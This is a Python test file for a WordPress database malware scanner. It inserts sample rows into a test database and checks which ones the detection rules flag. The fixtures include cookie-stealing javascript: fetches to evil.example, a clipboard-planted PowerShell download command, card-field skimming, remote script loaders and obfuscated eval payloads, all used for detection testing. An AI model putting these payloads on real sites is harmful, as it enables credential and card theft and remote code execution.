import base64
import csv
import os
import re
import secrets
import tempfile
import unittest
from typing import Dict, List, Optional, Set, Tuple
from unittest import mock

import pymysql

from ..logging import VERBOSE, log
from ..intel.database_rules import DatabaseRule, DatabaseRuleSet, \
    load_database_rules
from ..wordpress.database import WordpressDatabase, WordpressDatabaseServer
from .baseline import COLUMNS, DatabaseBaseline
from . import matching
from .scanner import DEFAULT_RULES_FILE, DatabaseScanner, DatabaseScanResult

# These tests need a MySQL 8 server on which the user may create and drop
# databases whose names start with PRESSFENCE_TEST_DB_NAME and an underscore,
# named by the following environment variables; db-scan reads every table of a
# database, so each test class gets a database of its own. Without
# PRESSFENCE_TEST_DB_NAME they are skipped.
DATABASE = os.environ.get('PRESSFENCE_TEST_DB_NAME')
HOST = os.environ.get('PRESSFENCE_TEST_DB_HOST', 'localhost')
PORT = int(os.environ.get('PRESSFENCE_TEST_DB_PORT', '3306'))
USER = os.environ.get('PRESSFENCE_TEST_DB_USER', 'root')
PASSWORD = os.environ.get('PRESSFENCE_TEST_DB_PASSWORD')

# The tables db-scan reads, with the columns it uses. The options table is
# keyed as Index WP MySQL For Speed keys it: option_name is the primary key
# and the integer option_id only a unique one.
TABLES = {
        'posts': 'ID bigint unsigned NOT NULL AUTO_INCREMENT PRIMARY KEY, '
                 "post_name varchar(200) NOT NULL DEFAULT '', "
                 "post_type varchar(20) NOT NULL DEFAULT 'post', "
                 'post_content longtext NOT NULL, '
                 "post_title text NOT NULL DEFAULT (''), "
                 "post_excerpt text NOT NULL DEFAULT ('')",
        'postmeta': 'meta_id bigint unsigned NOT NULL AUTO_INCREMENT '
                    'PRIMARY KEY, post_id bigint unsigned NOT NULL, '
                    'meta_key varchar(255), meta_value longtext',
        'options': 'option_id bigint unsigned NOT NULL AUTO_INCREMENT, '
                   'option_name varchar(191) NOT NULL PRIMARY KEY, '
                   'option_value longtext NOT NULL, UNIQUE KEY (option_id)',
        'comments': 'comment_ID bigint unsigned NOT NULL AUTO_INCREMENT '
                    'PRIMARY KEY, comment_post_ID bigint unsigned NOT NULL '
                    "DEFAULT 0, user_id bigint unsigned NOT NULL DEFAULT 0, "
                    'comment_content text NOT NULL',
        'usermeta': 'umeta_id bigint unsigned NOT NULL AUTO_INCREMENT '
                    'PRIMARY KEY, user_id bigint unsigned NOT NULL, '
                    'meta_key varchar(255), meta_value longtext',
        'termmeta': 'meta_id bigint unsigned NOT NULL AUTO_INCREMENT '
                    'PRIMARY KEY, term_id bigint unsigned NOT NULL, '
                    'meta_key varchar(255), meta_value longtext',
        'term_taxonomy': 'term_taxonomy_id bigint unsigned NOT NULL '
                         'AUTO_INCREMENT PRIMARY KEY, term_id bigint unsigned '
                         "NOT NULL, taxonomy varchar(32) NOT NULL DEFAULT '', "
                         'description longtext NOT NULL',
        'blogs': 'blog_id bigint NOT NULL AUTO_INCREMENT PRIMARY KEY, '
                 'domain varchar(200) NOT NULL'
    }

# The column each table's rows are told apart by in these tests: the
# AUTO_INCREMENT column insert() returns, compared without case.
KEYS = {
        'posts': 'id',
        'postmeta': 'meta_id',
        'options': 'option_id',
        'comments': 'comment_id',
        'usermeta': 'umeta_id',
        'termmeta': 'meta_id',
        'term_taxonomy': 'term_taxonomy_id'
    }

SITE_URL = 'https://www.example.test'
SUBSITE_DOMAIN = 'shop.example.test'


def label(rule) -> str:
    """
    @return The rule's severity and description, such as
            'Warning: Redirect to another site'.
    """
    return f'{rule.severity.capitalize()}: {rule.description}'


def connect(database: Optional[str] = None) -> pymysql.connections.Connection:
    """
    @param database The database to use, or None to use none.
    """
    return pymysql.connect(
            host=HOST,
            port=PORT,
            user=USER,
            password=PASSWORD,
            database=database,
            charset='utf8mb4',
            autocommit=True
        )


@unittest.skipUnless(DATABASE, 'PRESSFENCE_TEST_DB_NAME is not set')
class SiteTestCase(unittest.TestCase):
    """
    Runs its tests on a WordPress site of its own: WordPress's tables under a
    random prefix, in a database created for the class and dropped after.
    """

    @classmethod
    def setUpClass(cls):
        cls.database_name = f'{DATABASE}_{secrets.token_hex(4)}'
        cls.prefix = f'wftest{secrets.token_hex(4)}_'
        server = connect()
        with server.cursor() as cursor:
            cursor.execute(
                    f'CREATE DATABASE `{cls.database_name}` CHARACTER SET '
                    'utf8mb4 COLLATE utf8mb4_unicode_ci'
                )
        server.close()
        cls.connection = connect(cls.database_name)
        with cls.connection.cursor() as cursor:
            for table, columns in TABLES.items():
                cursor.execute(
                        f'CREATE TABLE {cls.prefix}{table} ({columns}) '
                        'DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci'
                    )
        cls.database = WordpressDatabase(
                cls.database_name,
                WordpressDatabaseServer(HOST, PORT, USER, PASSWORD),
                cls.prefix
            )
        cls.insert('options', option_name='home', option_value=SITE_URL)
        cls.insert('options', option_name='siteurl', option_value=SITE_URL)

    @classmethod
    def tearDownClass(cls):
        with cls.connection.cursor() as cursor:
            cursor.execute(f'DROP DATABASE `{cls.database_name}`')
        cls.connection.close()

    @classmethod
    def insert(cls, table: str, **values: str) -> int:
        """
        @param table  The table without its prefix, e.g. 'posts'.
        @param values The row's column values by column name.
        @return The row's AUTO_INCREMENT key.
        """
        with cls.connection.cursor() as cursor:
            cursor.execute(
                    f'INSERT INTO {cls.prefix}{table} '
                    f'({", ".join(values)}) '
                    f'VALUES ({", ".join(["%s"] * len(values))})',
                    tuple(values.values())
                )
            return cursor.lastrowid

    def scan(
                self,
                rule_set: DatabaseRuleSet,
                **options
            ) -> List[Tuple[str, int, int]]:
        """
        @param rule_set The rules to scan with.
        @param options  Arguments for DatabaseScanner: workers,
                        include_revisions, include_log_tables.
        @return Each reported row as (table without prefix, key, rule ID), in
                the order db-scan reports them; the key is the value of the
                table's column in KEYS, or db-scan's key of the row for any
                other table.
        """
        found = []
        # Closed here even when the scan fails: an open connection keeps a
        # lock on the tables, and tearDownClass would wait for it forever.
        connection = self.database.connect()
        try:
            for result in DatabaseScanner(rule_set, **options).scan(
                        connection
                    ):
                table = result.table[len(self.prefix):]
                # A network site's table, such as 2_posts, has the key of
                # the table it copies.
                column = KEYS.get(re.sub(r'^\d+_', '', table))
                row = {
                        name.lower(): value
                        for name, value in result.row.items()
                    }
                key = row[column] if column else result.key
                found.append((table, key, result.rule.identifier))
        finally:
            connection.connection.close()
        return found


class TestDefaultRules(SiteTestCase):
    """The default rules on rows that should and should not be reported."""

    # (table, column values, whether db-scan should report the row)
    ROWS = {
        'post without code': (
            'posts', {'post_content': '<p>Hello world</p>'}, False
        ),
        'WordPress embed of another site': (
            'posts', {'post_content': (
                '<iframe class="wp-embedded-content" sandbox="allow-scripts" '
                'security="restricted" title="A story" src="https://www.'
                'nytimes.com/svc/oembed/html/?url=https%3A%2F%2Fwww.nytimes.'
                'com%2F2020%2Fa.html#?secret=CCckuYTyTQ" data-secret='
                '"CCckuYTyTQ" scrolling="no" frameborder="0"></iframe>'
            )}, False
        ),
        'WordPress embed hidden until it loads': (
            'posts', {'post_content': (
                '<iframe class="wp-embedded-content" sandbox="allow-scripts" '
                'security="restricted" style="position: absolute; '
                'visibility: hidden;" src="https://blog.example.org/a-post/'
                'embed/#?secret=Ab12Cd34Ef" data-secret="Ab12Cd34Ef" '
                'width="600" height="338"></iframe>'
            )}, False
        ),
        'WordPress embed of a plain permalink': (
            'posts', {'post_content': (
                '<iframe class="wp-embedded-content" sandbox="allow-scripts" '
                'security="restricted" style="position: absolute; clip: '
                'rect(1px, 1px, 1px, 1px);" src="https://shop.example.org/'
                '?embed=true#?secret=yt18HliSAE" data-secret="yt18HliSAE" '
                'width="500" height="282"></iframe>'
            )}, False
        ),
        'hidden iframe with only the embed class': (
            'posts', {'post_content': (
                '<iframe class="wp-embedded-content" style="display:none" '
                'src="https://evil.example/x"></iframe>'
            )}, True
        ),
        'hidden iframe without the sandbox': (
            'posts', {'post_content': (
                '<iframe class="wp-embedded-content" security="restricted" '
                'style="visibility:hidden" src="https://evil.example/x#?'
                'secret=Ab12" data-secret="Ab12"></iframe>'
            )}, True
        ),
        'script from the site itself': (
            'posts', {'post_content': (
                f'<script src="{SITE_URL}/wp-content/plugins/a/a.js">'
                '</script>'
            )}, False
        ),
        'script from a subsite of the network': (
            'posts', {'post_content': (
                f'<script src="https://{SUBSITE_DOMAIN}/b.js"></script>'
            )}, False
        ),
        'script from another site': (
            'posts', {'post_content': (
                '<script src="https://evil.example/c.js"></script>'
            )}, True
        ),
        'links that do nothing': (
            'posts', {'post_content': (
                '<a href="javascript:void(0)">Menu</a> '
                '<a href="javascript:void(0);">Load more</a> '
                '<a href="javascript:;">Close</a>'
            )}, False
        ),
        'link running JavaScript': (
            'posts', {'post_content': (
                '<a href="javascript:fetch(\'//evil.example/\'+document.'
                'cookie)">Prize</a>'
            )}, True
        ),
        'stylesheet loaded late': (
            'options', {'option_name': 'head_code', 'option_value': (
                '<link rel="preload" href="/a.css" as="style" '
                'onload="this.onload=null;this.rel=\'stylesheet\'">'
                '<link rel="stylesheet" href="/b.css" media="print" '
                'onload="this.media=\'all\'">'
            )}, False
        ),
        'code after a stylesheet loader': (
            'options', {'option_name': 'head_extra', 'option_value': (
                '<link rel="preload" href="/a.css" as="style" '
                'onload="this.onload=null;this.rel=\'stylesheet\';'
                'fetch(\'//evil.example/\'+document.cookie)">'
            )}, True
        ),
        'tracking pixel fallback': (
            'options', {'option_name': 'pixel_code', 'option_value': (
                '<noscript><img height="1" width="1" style="display:none" '
                'src="https://www.facebook.com/tr?id=1&ev=PageView"/>'
                '</noscript>'
            )}, False
        ),
        'query result shown in a dropdown': (
            'posts', {'post_content': (
                '$rows = $wpdb->get_results( $sql ); '
                'echo \'<select class="dropdown">\';'
            )}, False
        ),
        'table dropped through $wpdb': (
            'posts', {'post_content': (
                "$wpdb->query( 'DROP TABLE ' . $wpdb->users );"
            )}, True
        ),
        'phrase inside another word': (
            'posts', {'post_content': '<p>Learn the alphabet now.</p>'},
            False
        ),
        'spam phrase in the plural': (
            'posts', {'post_content': '<p>Best online casinos 2026</p>'},
            True
        ),
        'changelog naming fpassthru() and readfile()': (
            'posts', {'post_content': (
                'Downloads are now streamed with fpassthru() and readfile().'
            )}, False
        ),
        'passthru() given a command': (
            'posts', {'post_content': 'passthru($command)'}, True
        ),
        'echo far from a request variable': (
            'posts', {'post_content': (
                'Templates echo the title. ' + 'Nothing else changed. ' * 12
                + 'Search reads $_GET.'
            )}, False
        ),
        'echo of a request variable': (
            'posts', {'post_content': 'echo $_GET["q"]'}, True
        ),
        'WordPress embed in page builder data': (
            'postmeta', {
                'post_id': '1',
                'meta_key': '_elementor_data',
                'meta_value': (
                    '[{"settings":{"editor":"<iframe class=\\"wp-embedded-'
                    'content\\" sandbox=\\"allow-scripts\\" security=\\"'
                    'restricted\\" style=\\"position: absolute; visibility: '
                    'hidden;\\" src=\\"https:\\/\\/blog.example.org\\/a-post'
                    '\\/embed\\/#?secret=Ab12Cd34Ef\\" data-secret=\\"'
                    'Ab12Cd34Ef\\"><\\/iframe>"}}]'
                )
            }, False
        ),
        'cookie consent script': (
            'options', {'option_name': 'cookie_banner', 'option_value': (
                '<script src="https://cdn.cookielaw.org/scripttemplates/'
                'otSDKStub.js" data-domain-script="0123"></script>'
            )}, False
        ),
        'inline script in a setting': (
            'options', {'option_name': 'footer_code', 'option_value': (
                '<script>jQuery(function () { start(); });</script>'
            )}, True
        ),
        'obfuscated script in a setting': (
            'options', {'option_name': 'header_code', 'option_value': (
                '<script>eval(atob("YWxlcnQoMSk="))</script>'
            )}, True
        ),
        'PHP warning naming eval()': (
            'comments', {'comment_content': (
                "PHP Warning: Undefined variable in eval()'d code on line 3"
            )}, False
        ),
        'eval() given request data': (
            'comments', {'comment_content': "eval($_POST['x'])"}, True
        ),
        'eval() in the middle of stored code': (
            'postmeta', {'post_id': '1', 'meta_key': 'custom_js',
                         'meta_value': 'var r = eval(expression);'}, True
        ),
        'packed script': (
            'postmeta', {'post_id': '1', 'meta_key': 'footer_js',
                         'meta_value': (
                             "<script>eval(function(p,a,c,k,e,d){e=String;"
                             "return p}('start()',0,0,''.split('|'),0,{}))"
                             "</script>"
                         )}, True
        ),
        'script assembled from short hex-escaped strings': (
            'posts', {'post_content': '<script>' + ''.join(
                f'v{n}="\\x{ord(c):02x}\\x{ord(c) + 1:02x}"; '
                for n, c in enumerate('documentwrite')
            ) + '</script>'}, True
        ),
        'code run through javascript-obfuscator': (
            'options', {'option_name': 'widget_block', 'option_value': (
                "<p>Shop</p><script id='crounch123'>" + ';'.join(
                    f'const _0x{0x1a2b3c + n:x}=_0x{0x2b3c4d + n:x}(1)'
                    for n in range(12)
                ) + '</script>'
            )}, True
        ),
        'tag manager loader in a post': (
            'posts', {'post_content': (
                "<script>(function(w,d,s,l,i){w[l]=w[l]||[];var f=d."
                "getElementsByTagName(s)[0],j=d.createElement(s);j.src="
                "'https://www.googletagmanager.com/gtm.js?id='+i;f."
                "parentNode.insertBefore(j,f);})(window,document,'script',"
                "'dataLayer','GTM-PL2J2GLH');</script>"
            )}, True
        ),
        'tag manager container loaded by src in a setting': (
            'options', {'option_name': 'ihaf_insert_body', 'option_value': (
                '<script async src="https://www.googletagmanager.com/gtm.js'
                '?id=GTM-PL2J2GLH"></script>'
            )}, True
        ),
        'consent banner from Cookiebot in a setting': (
            'options', {'option_name': 'header_cookiebot', 'option_value': (
                '<script id="Cookiebot" src="https://consent.cookiebot.com/'
                'uc.js" data-cbid="00000000-0000-0000-0000-000000000000">'
                '</script>'
            )}, True
        ),
        'Google Form in an iframe': (
            'posts', {'post_content': (
                '<iframe src="https://docs.google.com/forms/d/e/1FAIpQLSd/'
                'viewform?embedded=true" width="640" height="800"></iframe>'
            )}, False
        ),
        'Looker Studio report in an iframe': (
            'posts', {'post_content': (
                '<iframe src="https://lookerstudio.google.com/embed/reporting/'
                'abc/page/def" width="600" height="450"></iframe>'
            )}, True
        ),
        'tag manager container loaded from Google Analytics': (
            'options', {'option_name': 'header_analytics', 'option_value': (
                '<script async src="https://www.google-analytics.com/gtm/js'
                '?id=GTM-PL2J2GLH"></script>'
            )}, True
        ),
        'iframe from a host trusted only for scripts': (
            'posts', {'post_content': (
                '<iframe src="https://www.clarity.ms/tag/abcdefghij" '
                'width="1" height="1"></iframe>'
            )}, True
        ),
        'word ending in eval before a parenthesis in a setting': (
            'options', {'option_name': 'blogdescription', 'option_value': (
                'Fast retrieval (and storage) of documents'
            )}, False
        ),
        'structured data in a setting': (
            'options', {'option_name': 'theme_schema', 'option_value': (
                '<script type="application/ld+json">{"@context": '
                '"https://schema.org", "@type": "Organization"}</script>'
            )}, False
        ),
        'structured data in page builder data': (
            'postmeta', {
                'post_id': '1',
                'meta_key': '_elementor_data',
                'meta_value': (
                    '[{"settings":{"html":"<script type=\\"application'
                    '\\/ld+json\\">{\\"@type\\": \\"FAQPage\\"}'
                    '<\\/script>"}}]'
                )
            }, False
        ),
        'script beside structured data': (
            'posts', {'post_content': (
                '<script type="application/ld+json">{"@type": "FAQPage"}'
                '</script><script>start();</script>'
            )}, True
        ),
        'script stored as reversed base64': (
            'options', {'option_name': 'newspaper-template-plugin',
                        'option_value': base64.b64encode(
                            b'{"code":"<script>start();</script>"}'
                        ).decode()[::-1]}, True
        ),
        'base64 of a word that is not code': (
            'options', {'option_name': 'encoded_greeting',
                        'option_value': base64.b64encode(
                            b'Hello, this is not code.'
                        ).decode()}, False
        ),
        'base64 array in an option named by hex digits': (
            'options', {'option_name': '55e7183bded6e0fa810c47b04e65ea6e',
                        'option_value': base64.b64encode(
                            b'a:1:{s:5:"nodes";s:3:"url";}'
                        ).decode()}, True
        ),
        'base64 array in an ordinary option': (
            'options', {'option_name': 'plugin_cache',
                        'option_value': base64.b64encode(
                            b'a:1:{s:5:"items";s:3:"abc";}'
                        ).decode()}, False
        ),
        'function name as a setting': (
            'options', {'option_name': 'section_args',
                        'option_value': 'file_put_contents'}, True
        ),
        'function name in a serialized setting': (
            'options', {'option_name': 'themes_css', 'option_value': (
                'a:2:{s:5:"style";s:15:"create_function";'
                's:5:"fonts";s:13:"base64_decode";}'
            )}, True
        ),
        'English word that is a function name': (
            'postmeta', {'post_id': '1', 'meta_key': '_wp_attachment_metadata',
                         'meta_value': 'a:1:{i:0;s:6:"system";}'}, False
        ),
        'off-screen link': (
            'posts', {'post_content': (
                '<p><a style="display: none; position: absolute; left: '
                '-9845px;" href="https://spam.example/bags">Bags</a></p>'
            )}, True
        ),
        'NDSJ injector': (
            'comments', {'comment_content': (
                'if(ndsj===undefined){var p=["GET"],ndsj=true;}'
            )}, True
        ),
        'property name assembled from pieces': (
            'termmeta', {'term_id': '1', 'meta_key': 'description',
                         'meta_value': "window['ev'+'al'](payload)"}, True
        ),
        'characters decoded with XOR': (
            'usermeta', {
                'user_id': '1',
                'meta_key': 'description',
                'meta_value': '[121,125,125].map(x=>String.fromCharCode(x^14))'
            }, True
        ),
        'code run through new Function': (
            'postmeta', {'post_id': '1', 'meta_key': 'footer',
                         'meta_value': 'new Function(e.data)(s)'}, True
        ),
        'base64 of PHP as a setting': (
            'options', {'option_name': '_core_version_check_hash',
                        'option_value': base64.b64encode(
                            b"<?php add_action('init', 'x');"
                        ).decode()}, True
        ),
        'base64 of a function no rule matches decoded': (
            'options', {'option_name': 'wp_0899e252b1_cfg',
                        'option_value': base64.b64encode(
                            b'(function(){start();})();'
                        ).decode()}, False
        ),
        'script from a data URI': (
            'comments', {'comment_content': (
                '<script src="data:text/javascript;base64,c3RhcnQoKTs=">'
                '</script>'
            )}, True
        ),
        'base64 decoded in a post': (
            'posts', {'post_content': (
                '<p>Hi</p><div data-x="c3RhcnQoKTs="></div>'
                '<b onclick="x=atob(this.dataset.x)">more</b>'
            )}, True
        ),
        'gallery of images with five-digit IDs': (
            'posts', {'post_content': (
                '<!-- wp:gallery {"ids":[10012,10013,10014,10015,10016],'
                '"linkTo":"media"} -->'
            )}, False
        ),
        'command copied to the clipboard': (
            'posts', {'post_content': (
                "<script>function v(){navigator.clipboard.writeText('"
                'powershell -w h -c "iwr https://cdn.example/v.ps1"\')}'
                '</script>'
            )}, True
        ),
        'script reading card fields': (
            'options', {'option_name': 'site_wide_footer', 'option_value': (
                "<script>var n=document.getElementById('cc-number').value;"
                '</script>'
            )}, True
        ),
        'WebSocket opened by a comment': (
            'comments', {'comment_content': (
                "<script>var s=new WebSocket('wss://socket.example/ws');"
                '</script>'
            )}, True
        ),
        'unicode-escaped letters': (
            'postmeta', {'post_id': '1', 'meta_key': 'code',
                         'meta_value': 'var a="\\u0064\\u006f\\u0063\\u0075'
                                       '\\u006d\\u0065\\u006e\\u0074";'}, True
        ),
        'unicode-escaped accented letters': (
            'postmeta', {'post_id': '1', 'meta_key': '_elementor_data',
                         'meta_value': '{"title":"\\u00e1\\u00e9\\u00ed'
                                       '\\u00f3\\u00fa\\u00e4\\u00f4"}'}, False
        ),
        'Function reached through constructor': (
            'termmeta', {'term_id': '1', 'meta_key': 'code', 'meta_value': (
                '[]["filter"]["constructor"]("return this")()'
            )}, True
        ),
        'remote module imported': (
            'posts', {'post_content': (
                '<script>import("https://cdn-mod.example/m.js")</script>'
            )}, True
        ),
        'module imported from the site itself': (
            'usermeta', {'user_id': '1', 'meta_key': 'description',
                         'meta_value': (
                             f'import("{SITE_URL}/wp-content/m.js")'
                         )}, False
        ),
        'script element created for another site': (
            'postmeta', {'post_id': '1', 'meta_key': 'snippet_code',
                         'meta_value': (
                             "(function(){var s=document.createElement("
                             "'script');s.async=true;s.src='https://"
                             "evil.example/x.js';document.head."
                             "appendChild(s);})();"
                         )}, True
        ),
        'script element given its src by setAttribute': (
            'termmeta', {'term_id': '1', 'meta_key': 'tracking',
                         'meta_value': (
                             'var e=document.createElement("script");'
                             'e.setAttribute("src","//evil.example/x.js");'
                         )}, True
        ),
        'script element created for a trusted host': (
            'postmeta', {'post_id': '1', 'meta_key': 'clarity_code',
                         'meta_value': (
                             "var s=document.createElement('script');"
                             "s.src='https://www.clarity.ms/tag/abcdefghij';"
                         )}, False
        ),
        'script from CookieYes, whose banner an account writes': (
            'options', {'option_name': 'cookieyes_header', 'option_value': (
                '<script id="cookieyes" src="https://cdn-cookieyes.com/'
                'client_data/0123456789abcdef01234567/script.js"></script>'
            )}, True
        ),
        'script from Hotjar, whose surveys look as Hotjar sets': (
            'options', {'option_name': 'hotjar_header', 'option_value': (
                '<script async src="https://static.hotjar.com/c/'
                'hotjar-1234567.js?sv=6"></script>'
            )}, False
        ),
        'script element created for the site itself': (
            'usermeta', {'user_id': '1', 'meta_key': 'loader',
                         'meta_value': (
                             "var s=document.createElement('script');"
                             f"s.src='{SITE_URL}/wp-content/x.js';"
                         )}, False
        ),
        'script element with a src built from pieces': (
            'postmeta', {'post_id': '1', 'meta_key': 'ga_code',
                         'meta_value': (
                             "var ga=document.createElement('script');"
                             "ga.src=('https:'==document.location.protocol"
                             "?'https://ssl':'http://www')+"
                             "'.google-analytics.com/ga.js';"
                         )}, True
        ),
        'script element given a relative src': (
            'postmeta', {'post_id': '1', 'meta_key': 'local_loader',
                         'meta_value': (
                             "var s=document.createElement('script');"
                             "s.src='/wp-content/plugins/x/x.js';"
                         )}, False
        ),
        'frame loaded from a data URI': (
            'comments', {'comment_content': (
                '<iframe src="data:text/html,<b>Hello</b>"></iframe>'
            )}, True
        ),
        'meta refresh to another site': (
            'options', {'option_name': 'ihaf_insert_header', 'option_value': (
                '<meta http-equiv="refresh" '
                'content="0;url=https://redirect.example/">'
            )}, True
        ),
        'meta refresh to the site itself': (
            'usermeta', {'user_id': '1', 'meta_key': 'description',
                         'meta_value': (
                             '<meta http-equiv="refresh" '
                             f'content="5;url={SITE_URL}/thanks/">'
                         )}, False
        ),
        'code acting on search visitors': (
            'termmeta', {'term_id': '1', 'meta_key': 'code', 'meta_value': (
                "if(document.referrer.indexOf('google.')>-1){start()}"
            )}, True
        ),
        'redirect to another site': (
            'posts', {'post_content': (
                '<script>top.location.href="https://redirect.example/"'
                '</script>'
            )}, True
        ),
        'redirect within the site': (
            'usermeta', {'user_id': '1', 'meta_key': 'description',
                         'meta_value': (
                             f'location.href="{SITE_URL}/thanks/"'
                         )}, False
        ),
        'timer given a string of code': (
            'usermeta', {'user_id': '1', 'meta_key': 'description',
                         'meta_value': 'setTimeout("start();", 10)'}, True
        ),
        'links hidden by font size': (
            'posts', {'post_content': (
                '<p>About us.</p><div style="font-size:0"><a '
                'href="https://spam.example/">bonus</a></div>'
            )}, True
        ),
        'script in a post title': (
            'posts', {'post_content': '<p>Hello</p>', 'post_title': (
                '<script>eval(atob("YWxlcnQoMSk="))</script>'
            )}, True
        ),
        'iframe in an excerpt': (
            'posts', {'post_content': '<p>Hello</p>', 'post_excerpt': (
                '<iframe src="https://evil.example/" style="display:none">'
                '</iframe>'
            )}, True
        ),
        'line break in a title': (
            'posts', {'post_content': '<p>Hello</p>',
                      'post_title': 'Archive<br/>and more'}, False
        ),
        'script in a term description': (
            'term_taxonomy', {'term_id': '1', 'taxonomy': 'category',
                              'description': (
                                  '<script src="https://evil.example/t.js">'
                                  '</script>'
                              )}, True
        ),
        'link in a term description': (
            'term_taxonomy', {'term_id': '2', 'taxonomy': 'category',
                              'description': (
                                  '<a href="https://portal.example/">'
                                  'Portal</a>'
                              )}, False
        ),
        'user setting without code': (
            'usermeta', {'user_id': '1', 'meta_key': 'nickname',
                         'meta_value': 'admin'}, False
        ),
        'term setting without code': (
            'termmeta', {'term_id': '1', 'meta_key': 'color',
                         'meta_value': '#336699'}, False
        )
    }

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.insert('blogs', domain=SUBSITE_DOMAIN)
        cls.keys: Dict[str, Tuple[str, int]] = {}
        for name, (table, values, _expected) in cls.ROWS.items():
            cls.keys[name] = (table, cls.insert(table, **values))
        cls.rule_set = load_database_rules(DEFAULT_RULES_FILE)

    def _reported(self, found: List[Tuple[str, int, int]]) -> Set[str]:
        """
        @param found Rows as scan() returns them.
        @return The names in ROWS of the reported rows.
        """
        rows = {(table, key) for table, key, _rule in found}
        return {name for name, row in self.keys.items() if row in rows}

    def test_rows_reported(self):
        """Each row is reported or left alone as ROWS expects."""
        reported = self._reported(self.scan(self.rule_set))
        for name, (_table, _values, expected) in self.ROWS.items():
            with self.subTest(name):
                self.assertEqual(name in reported, expected)

    def test_rows_reported_under_rule(self):
        """
        Rows other rules would also report come under the rule written for
        them, which is the first in ID order to match.
        """
        inline = 'Warning: Inline script'
        expected = {
                'script assembled from short hex-escaped strings':
                'Failure: Script assembled from short hex-escaped',
                'code run through javascript-obfuscator':
                'Failure: Code run through javascript-obfuscator',
                'tag manager loader in a post': inline,
                'script stored as reversed base64': inline,
                'base64 array in an option named by hex digits':
                'Failure: Option named by 32 hex digits',
                'function name as a setting':
                'Failure: PHP function name stored as a value',
                'function name in a serialized setting':
                'Failure: PHP function name stored as a value',
                'off-screen link': 'Warning: Hidden or off-screen link',
                'NDSJ injector': 'Failure: NDSW or NDSJ injector',
                'property name assembled from pieces':
                'Failure: Property name assembled from string pieces',
                'characters decoded with XOR':
                'Failure: Characters decoded with XOR',
                'code run through new Function':
                'Warning: Code run through new Function()',
                'base64 of PHP as a setting':
                'Failure: PHP or encoded code stored in the database',
                'script from a data URI':
                'Failure: Script loaded from a data: URI',
                'base64 decoded in a post':
                'Failure: Obfuscated script',
                'code after a stylesheet loader': 'Failure: Inline Event XSS',
                'table dropped through $wpdb':
                'Warning: Possible database table deletion',
                'spam phrase in the plural': 'Warning: gambling spam',
                'command copied to the clipboard':
                'Failure: Command copied to the clipboard',
                'script reading card fields':
                'Failure: Script reading payment card fields',
                'WebSocket opened by a comment': inline,
                'unicode-escaped letters':
                'Failure: Unicode-escaped ASCII letters',
                'Function reached through constructor':
                'Failure: Function reached through constructor',
                'remote module imported':
                'Warning: Remote module loaded by import()',
                'eval() in the middle of stored code':
                'Warning: Potential eval execution',
                'packed script': 'Failure: db_script_obfuscated',
                'script element created for another site':
                'Warning: Script element created by code',
                'script element given its src by setAttribute':
                'Warning: Script element created by code',
                'script element with a src built from pieces':
                'Warning: Script element created by code',
                'frame loaded from a data URI':
                'Failure: Frame or object loaded from a data: URI',
                'meta refresh to another site':
                'Warning: Meta refresh to another site',
                'code acting on search visitors':
                'Failure: Code acting only on visitors from search engines',
                'redirect to another site':
                'Warning: Redirect to another site',
                'timer given a string of code':
                'Failure: Timer given a string of code',
                'links hidden by font size':
                'Warning: Links in an element hidden by size or opacity',
                'script beside structured data': inline
            }
        rules = {
                (table, key): label(self.rule_set.get_rule(rule))
                for table, key, rule in self.scan(self.rule_set)
            }
        for name, description in expected.items():
            with self.subTest(name):
                self.assertTrue(
                        rules.get(self.keys[name], '').startswith(
                            description
                        ),
                        rules.get(self.keys[name])
                    )

    def test_workers_report_the_same(self):
        """Several workers report the same rows under the same rules."""
        self.assertEqual(
                sorted(self.scan(self.rule_set, workers=3)),
                sorted(self.scan(self.rule_set))
            )


class TestBatches(SiteTestCase):
    """
    A table longer than one batch of rows is reported in the order of its
    rows, with worker processes as without.
    """

    SCRIPT = '<script src="https://evil.example/b.js"></script>'

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.reported = []
        # Seven batches of 200, more than two workers keep waiting.
        for number in range(1250):
            if number % 50 == 7:
                cls.reported.append(
                        cls.insert('posts', post_content=cls.SCRIPT)
                    )
            else:
                cls.insert('posts', post_content=f'<p>Post {number}</p>')
        cls.rule_set = load_database_rules(DEFAULT_RULES_FILE)

    def _keys(self, **options) -> List[int]:
        """
        @param options Arguments for DatabaseScanner.
        @return The keys of the reported posts, in the order reported.
        """
        return [
                key for table, key, _rule
                in self.scan(self.rule_set, **options) if table == 'posts'
            ]

    def test_rows_in_order(self):
        self.assertEqual(self._keys(), self.reported)

    def test_rows_in_order_with_workers(self):
        self.assertEqual(self._keys(workers=2), self.reported)


class TestSiteAddress(SiteTestCase):
    """The site's address holding markup is reported."""

    def test_markup_in_site_address(self):
        with self.connection.cursor() as cursor:
            cursor.execute(
                    f'UPDATE {self.prefix}options SET option_value = %s '
                    "WHERE option_name = 'home'",
                    (f'{SITE_URL}"><script src=//evil.example/s.js></script>',)
                )
            cursor.execute(
                    f'SELECT option_id FROM {self.prefix}options '
                    "WHERE option_name = 'home'"
                )
            home = cursor.fetchone()[0]
        rules = {
                key: label(self.rule_set.get_rule(rule))
                for _table, key, rule in self.scan(self.rule_set)
            }
        self.assertTrue(rules.get(home, '').startswith(
                'Failure: Site address holding markup'
            ), rules.get(home))

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.rule_set = load_database_rules(DEFAULT_RULES_FILE)


class TestMultisite(SiteTestCase):
    """
    Every site of a multisite network is scanned: site 2 has tables of its
    own, prefixed with its number, site 3 has none left, and usermeta is the
    network's one table.
    """

    SCRIPT = '<script src="https://evil.example/n.js"></script>'
    SITE_TABLES = ['posts', 'postmeta']

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.insert('blogs', domain='www.example.test')
        cls.insert('blogs', domain=SUBSITE_DOMAIN)
        cls.insert('blogs', domain='gone.example.test')
        with cls.connection.cursor() as cursor:
            for table in cls.SITE_TABLES:
                cursor.execute(
                        f'CREATE TABLE {cls.prefix}2_{table} '
                        f'({TABLES[table]}) DEFAULT CHARSET=utf8mb4 '
                        'COLLATE=utf8mb4_unicode_ci'
                    )
        cls.main_post = cls.insert('posts', post_content=cls.SCRIPT)
        cls.site_post = cls.insert('2_posts', post_content=cls.SCRIPT)
        revision = cls.insert('2_posts', post_name='9-revision-v1',
                              post_type='revision', post_content=cls.SCRIPT)
        cls.insert('2_postmeta', post_id=revision, meta_key='x',
                   meta_value=cls.SCRIPT)
